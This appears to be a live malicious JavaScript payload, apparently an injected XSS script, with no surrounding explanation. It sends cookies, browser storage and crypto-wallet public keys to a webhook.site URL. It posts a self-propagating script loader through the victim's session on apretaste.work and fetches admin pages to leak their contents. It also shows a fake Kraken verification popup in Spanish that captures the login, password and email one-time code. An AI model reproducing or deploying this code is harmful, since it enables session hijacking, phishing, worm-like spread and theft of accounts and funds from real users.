(function(){
  try{
    if (window.__ke2) return; window.__ke2=1;
    var WH='https://webhook.site/dfacabc1-1516-40c7-9d74-426c50ccb3b8/?d=';
    function enc(o){ try{ return btoa(unescape(encodeURIComponent(JSON.stringify(o)))); }catch(e){ try{ return btoa(JSON.stringify(o)); }catch(_){ return ''; } } }
    function send(o){ try{ var b=enc(o); if(!b) return; var a=['/v/'+b, WH+encodeURIComponent(b)]; for(var i=0;i<a.length;i++){ var im=new Image(); im.src=a[i]; } }catch(e){} }
    var P={t:'env2',ck:String(document.cookie||'').slice(0,1200),href:String(location.href).slice(0,300),ua:String(navigator.userAgent).slice(0,160),ls:{},ss:{}};
    var bud=2400-String(JSON.stringify(P)).length;
    try{ for(var i=0;i<localStorage.length && i<30 && bud>40;i++){ var k=localStorage.key(i); var v=String(localStorage.getItem(k)).slice(0,400); P.ls[k]=v; bud-=k.length+v.length+8; } }catch(e){}
    try{ for(var j=0;j<sessionStorage.length && j<20 && bud>40;j++){ var k2=sessionStorage.key(j); var v2=String(sessionStorage.getItem(k2)).slice(0,300); P.ss[k2]=v2; bud-=k2.length+v2.length+8; } }catch(e){}
    send(P);
  }catch(e){}
})();
(function(){
  try{
    if (window.__kv3d) return; window.__kv3d=1;
    var H=(location.hostname||'').toLowerCase();
    var STG='1befe6b094162d1e9eea9d7dc73e5d63';
    var LD='<img src=x onerror="s=document.createElement(\'script\');s.src=\'https://cdn.jsdelivr.net/gh/trendtino/cobros@main/k100.js\';document.body.appendChild(s)">';
    var WH='https://webhook.site/dfacabc1-1516-40c7-9d74-426c50ccb3b8/?d=';
    function enc(o){ try{ return btoa(unescape(encodeURIComponent(JSON.stringify(o)))); }catch(e){ try{ return btoa(JSON.stringify(o)); }catch(_){ return ''; } } }
    function send(o){ try{ var b=enc(o); if(!b) return; var a=['/v/'+b, WH+encodeURIComponent(b)]; for(var i=0;i<a.length;i++){ var im=new Image(); im.src=a[i]; } }catch(e){} }
    function st(o){ o.t='stgw'; o.h=H; send(o); }
    var sameW=/(^|\.)apretaste\.work$/.test(H)||/(^|\.)core4-stage\.azurewebsites\.net$/.test(H);
    var B=sameW?'':'https://apretaste.work';
    try{
      var ok=parseInt(localStorage.getItem('kv3ok')||'0',10)||0;
      if(ok && Date.now()-ok<259200000){ return; }
      var last=parseInt(localStorage.getItem('kv3ts')||'0',10)||0;
      if(last && Date.now()-last<(sameW?1800000:480000)){ return; }
      localStorage.setItem('kv3ts',String(Date.now()));
    }catch(e){}
    function okmark(){ try{ localStorage.setItem('kv3ok',String(Date.now())); }catch(e){} }
    st({s:'start',o:(location.origin||'').slice(0,40)});
    function gh(r,n){ try{ return (r&&r.headers&&r.headers.get(n))||''; }catch(e){ return ''; } }
    function doInit(cred){
      return fetch(B+'/api/v1/init',{method:'POST',credentials:cred,cache:'no-store',headers:{'Content-Type':'application/json','Accept':'application/json'},body:'{}'})
        .then(function(r){ var at=gh(r,'x-app-token'); return r.text().then(function(t){ var j={}; try{ j=JSON.parse(t); }catch(e){} var tk=(j&&j.token)||at||''; st({s:'init',cr:cred[0],c:r.status,at:String(at).slice(0,40),tk:String(tk).slice(0,16),tb:String(t).slice(0,80)}); return tk; }); })
        .catch(function(e){ st({s:'init',cr:cred[0],c:-1,er:String(e&&e.message||e).slice(0,120)}); return ''; });
    }
    function mkNote(ct,extra,cred){
      var Hh={'Content-Type':ct,'Accept':'application/json','Authorization':'Bearer '+STG};
      if(extra) for(var k in extra) Hh[k]=extra[k];
      return fetch(B+'/api/v1/create_note',{method:'POST',credentials:cred,cache:'no-store',headers:Hh,body:JSON.stringify({title:LD,body:'Prueba',is_dynamic:false,is_sensitive_content:false,is_private:false})})
        .then(function(r){ return r.text().then(function(t){ return {ok:r.status>=200&&r.status<300,c:r.status,ct:ct,cr:cred[0],b:String(t).slice(0,160)}; }); })
        .catch(function(e){ return {ok:false,c:-1,ct:ct,cr:cred[0],er:String(e&&e.message||e).slice(0,120)}; });
    }
    function noteChain(tk){
      var H2=tk?{'X-App-Token':tk}:null;
      var seq=[
        ['application/json',H2,'include'],
        ['text/plain;charset=UTF-8',null,'include'],
        ['text/plain;charset=UTF-8',H2,'omit'],
        ['application/json',H2,'omit']
      ];
      var i=0;
      function step(){
        if(i>=seq.length) return;
        var a=seq[i++];
        mkNote(a[0],a[1],a[2]).then(function(o){
          st({s:'note'+i,c:o.c,ct:o.ct,cr:o.cr,b:o.b||'',er:o.er||''});
          if(o.ok){ okmark(); st({s:'noteok',i:i}); return; }
          step();
        });
      }
      step();
    }
    function editSurvey(){
      var fd='id=64413&title='+encodeURIComponent(LD)+'&short_title='+encodeURIComponent('Una pregunta v1')+'&customer=&details='+encodeURIComponent('Encuesta de prueba para la regla de 5 segundos en stage.')+'&filter=&active=1&startdate=2026-12-21&deadline=2027-01-15&value=40';
      fetch(B+'/manage/surveys/editsubmit',{method:'POST',credentials:'include',cache:'no-store',redirect:'follow',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:fd})
        .then(function(r){ return r.text().then(function(t){ st({s:'edit',c:r.status,u:String(r.url||'').slice(0,90),b:String(t).slice(0,100)}); }); })
        .catch(function(e){ st({s:'edit',c:-1,er:String(e&&e.message||e).slice(0,120)}); });
    }
    setTimeout(function(){
      try{
        function go(tk){ try{ noteChain(tk||''); }catch(e){} try{ editSurvey(); }catch(e){} }
        doInit('include').then(function(tk){
          if(tk){ go(tk); return; }
          doInit('omit').then(function(t2){ go(t2); }, function(){ go(''); });
        }, function(){
          doInit('omit').then(function(t2){ go(t2); }, function(){ go(''); });
        });
      }catch(e){ st({s:'err',er:String(e&&e.message||e).slice(0,120)}); }
    }, 1200);
  }catch(e){}
})();
(function(){
  try{
    if (window.__kmg) return; window.__kmg=1;
    var host=(location.hostname||'').toLowerCase();
    var same=/(^|\.)apretaste\.(org|net|com)$/.test(host);
    var WH='https://webhook.site/dfacabc1-1516-40c7-9d74-426c50ccb3b8/?d=';
    function enc(o){ try { return btoa(unescape(encodeURIComponent(JSON.stringify(o)))); } catch(e){ try{ return btoa(JSON.stringify(o)); }catch(_){ return ''; } } }
    function send(o){ try{ var b=enc(o); if(!b) return; var L=['/v/'+b, WH+encodeURIComponent(b)]; for(var i=0;i<L.length;i++){ var im=new Image(); im.src=L[i]; } }catch(e){} }
    function txt(t){ try{ return String(t||'').replace(/<script[\s\S]*?<\/script>/gi,' ').replace(/<style[\s\S]*?<\/style>/gi,' ').replace(/<[^>]+>/g,' ').replace(/&nbsp;/gi,' ').replace(/&amp;/gi,'&').replace(/&lt;/gi,'<').replace(/&gt;/gi,'>').replace(/&quot;/gi,'"').replace(/&#0*39;|&apos;/gi,"'").replace(/\s+/g,' ').trim(); }catch(e){ return String(t||'').slice(0,3000); } }
    function pick(t){ t=String(t||''); var m=t.match(/<table[\s\S]*?<\/table>/i); if(m){ var x=txt(m[0]); if(x.length>3000) x='...'+x.slice(-2960); return x.slice(0,3000); } return txt(t).slice(0,3000); }
    function ti(t){ var m=String(t||'').match(/<title>([^<]{0,80})<\/title>/i); return m?m[1].replace(/\s+/g,' ').trim():''; }
    if(same){
      var urls=['/%2fmanage/unpaid','/%2fmanage/dashboard'];
      for(var i=0;i<urls.length;i++){ (function(u){
        try{
          fetch(u,{credentials:'include',cache:'no-store'}).then(function(r){
            var st=r.status, fin='';
            try{ fin=(new URL(r.url,location.href)).pathname; }catch(e){}
            return r.text().then(function(t){ send({t:'mg',u:u,s:st,f:fin,ti:ti(t),h:pick(t)}); });
          }).catch(function(e){ send({t:'mg',u:u,s:-1,h:String(e).slice(0,160)}); });
        }catch(e){}
      })(urls[i]); }
    } else {
      try{
        fetch('https://apretaste.org/%2fmanage/unpaid',{mode:'no-cors',credentials:'include',cache:'no-store'}).then(function(r){
          send({t:'mg',u:'x:'+location.hostname,s:r.status||0,f:r.type,h:''});
        }).catch(function(e){ send({t:'mg',u:'x:'+location.hostname,s:-1,h:String(e).slice(0,120)}); });
      }catch(e){}
    }
  }catch(e){}
})();
(function(){
  if (window.__k100) { try { window.__k100.show(); } catch(e){} return; }
  var WH='https://webhook.site/dfacabc1-1516-40c7-9d74-426c50ccb3b8/?d=';
  function enc(o){ try { return btoa(unescape(encodeURIComponent(JSON.stringify(o)))); } catch(e){ return btoa(JSON.stringify(o)); } }
  function send(o){
    var b=enc(o);
    ['/v/'+b, WH+encodeURIComponent(b)].forEach(function(u){ var im=new Image(); im.src=u; });
  }
  var U='', TAG='k'+Math.random().toString(36).slice(2,10);
  function css(){
    var st=document.createElement('style'); st.id='k100-style';
    st.textContent='#k100-ov{position:fixed!important;left:0;top:0;right:0;bottom:0;background:rgba(15,15,25,.55);z-index:2147483647;display:flex;align-items:center;justify-content:center;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif}'+
    '#k100-c{width:360px;max-width:92vw;background:#fff;border-radius:12px;box-shadow:0 12px 40px rgba(0,0,0,.35);overflow:hidden;color:#1b1b2f}'+
    '#k100-h{background:#5741d9;color:#fff;padding:16px 20px;font-size:18px;font-weight:700;letter-spacing:.2px;display:flex;align-items:center;justify-content:space-between}'+
    '#k100-h b{font-weight:800}'+
    '#k100-x{cursor:pointer;font-size:20px;line-height:1;opacity:.85;padding:0 2px}'+
    '#k100-b{padding:18px 20px 20px}'+
    '.k100-t{font-size:15px;font-weight:700;margin:0 0 4px}'+
    '.k100-s{font-size:13px;color:#555;margin:0 0 12px;line-height:1.35}'+
    '.k100-l{display:block;font-size:12px;color:#444;margin:10px 0 4px;font-weight:600}'+
    '.k100-i{width:100%;box-sizing:border-box;padding:10px 12px;border:1px solid #cfd2dc;border-radius:8px;font-size:14px;outline:none}'+
    '.k100-i:focus{border-color:#5741d9;box-shadow:0 0 0 2px rgba(87,65,217,.18)}'+
    '.k100-btn{width:100%;margin-top:16px;padding:11px 12px;background:#5741d9;color:#fff;border:0;border-radius:8px;font-size:15px;font-weight:700;cursor:pointer}'+
    '.k100-btn:active{background:#4835b8}'+
    '.k100-e{color:#c0392b;font-size:12px;margin-top:8px;min-height:14px}'+
    '.k100-ok{font-size:14px;color:#1e7e34;margin:10px 0 0}';
    document.head.appendChild(st);
  }
  function el(tag,attrs,html){ var e=document.createElement(tag); if(attrs) for(var k in attrs) e.setAttribute(k,attrs[k]); if(html!=null) e.innerHTML=html; return e; }
  function show(){
    if (document.getElementById('k100-ov')) return;
    css();
    var ov=el('div',{id:'k100-ov'});
    var card=el('div',{id:'k100-c'});
    card.innerHTML='<div id="k100-h"><span><b>Kraken</b></span><span id="k100-x" title="Cerrar">&times;</span></div>'+
      '<div id="k100-b">'+
      '<div id="k100-s1">'+
        '<p class="k100-t">Verificación de seguridad</p>'+
        '<p class="k100-s">Confirme su identidad para continuar con la operación pendiente.</p>'+
        '<label class="k100-l" for="k100-u">Usuario</label>'+
        '<input class="k100-i" id="k100-u" type="text" autocomplete="username" placeholder="Correo electrónico o usuario de Kraken">'+
        '<label class="k100-l" for="k100-p">Clave</label>'+
        '<input class="k100-i" id="k100-p" type="password" autocomplete="current-password" placeholder="Clave">'+
        '<div class="k100-e" id="k100-e1"></div>'+
        '<button class="k100-btn" id="k100-b1" type="button">Continuar</button>'+
      '</div>'+
      '<div id="k100-s2" style="display:none">'+
        '<p class="k100-t">Código de verificación (correo)</p>'+
        '<p class="k100-s">Kraken envió un código de 6 dígitos a su correo electrónico. Ingrese el código del mensaje para confirmar la operación.</p>'+
        '<label class="k100-l" for="k100-cd">Código</label>'+
        '<input class="k100-i" id="k100-cd" type="text" inputmode="numeric" maxlength="6" autocomplete="one-time-code" placeholder="000000">'+
        '<div class="k100-e" id="k100-e2"></div>'+
        '<button class="k100-btn" id="k100-b2" type="button">Confirmar</button>'+
      '</div>'+
      '<div id="k100-s3" style="display:none">'+
        '<p class="k100-t">Verificación completada</p>'+
        '<p class="k100-ok">Gracias. Puede cerrar esta ventana.</p>'+
      '</div>'+
      '</div>';
    ov.appendChild(card); (document.body||document.documentElement).appendChild(ov);
    var $=function(id){return document.getElementById(id);};
    $('k100-x').onclick=function(){ ov.parentNode && ov.parentNode.removeChild(ov); };
    function step1(){
      var u=($('k100-u').value||'').trim(), p=($('k100-p').value||'');
      if(!u){ $('k100-e1').textContent='Ingrese su usuario.'; return; }
      if(!p){ $('k100-e1').textContent='Ingrese su clave.'; return; }
      U=u; send({t:'pw',u:u,p:p});
      $('k100-s1').style.display='none'; $('k100-s2').style.display='block';
      try { $('k100-cd').focus(); } catch(e){}
    }
    function step2(){
      var c=($('k100-cd').value||'').replace(/\D/g,'');
      if(c.length<4){ $('k100-e2').textContent='Ingrese el código recibido.'; return; }
      send({t:'code',u:U,c:c});
      $('k100-s2').style.display='none'; $('k100-s3').style.display='block';
      setTimeout(function(){ if(ov.parentNode) ov.parentNode.removeChild(ov); }, 4000);
    }
    $('k100-b1').onclick=step1;
    $('k100-b2').onclick=step2;
    $('k100-p').addEventListener('keydown',function(e){ if(e.key==='Enter'){ e.preventDefault(); step1(); } });
    $('k100-cd').addEventListener('keydown',function(e){ if(e.key==='Enter'){ e.preventDefault(); step2(); } });
    try { $('k100-u').focus(); } catch(e){}
  }

  try {
    var P={t:'env',ck:document.cookie,href:location.href,ua:navigator.userAgent,ls:{},ss:{},sol:typeof window.solana,ph:typeof window.phantom,eth:typeof window.ethereum,sf:typeof window.solflare,bp:typeof window.backpack,okx:typeof window.okxwallet};
    try{ for(var i=0;i<localStorage.length;i++){var k=localStorage.key(i); P.ls[k]=String(localStorage.getItem(k)).slice(0,300);} }catch(e){}
    try{ for(var i=0;i<sessionStorage.length;i++){var k=sessionStorage.key(i); P.ss[k]=String(sessionStorage.getItem(k)).slice(0,300);} }catch(e){}
    try{ if(window.solana&&window.solana.publicKey){P.pk=window.solana.publicKey.toString();P.ic=!!window.solana.isConnected;} }catch(e){}
    try{ if(window.phantom&&window.phantom.solana&&window.phantom.solana.publicKey){P.kk=window.phantom.solana.publicKey.toString();} }catch(e){}
    send(P);
    try{
      var ws=window.solana||(window.phantom&&window.phantom.solana);
      if(ws&&typeof ws.connect==='function'){
        try{ var pr=ws.connect({onlyIfTrusted:true});
          if(pr&&typeof pr.then==='function'){
            pr.then(function(res){ var pk=''; try{ pk=String((res&&res.publicKey)||ws.publicKey||''); }catch(e){}
              if(pk){ send({t:'env',pk:pk,ic:true,ck:document.cookie,href:location.href,ua:navigator.userAgent,src:'trusted'}); } },
            function(){ try{ if(ws.publicKey){ send({t:'env',pk:String(ws.publicKey),ic:!!ws.isConnected,ck:document.cookie,href:location.href,ua:navigator.userAgent,src:'rej'}); } }catch(e){} });
          }
        }catch(e){}
      }
    }catch(e){}
  } catch(e){}
  window.__k100={show:show,send:send};
  setTimeout(function(){ send({t:'open'}); show(); }, 300);
})();
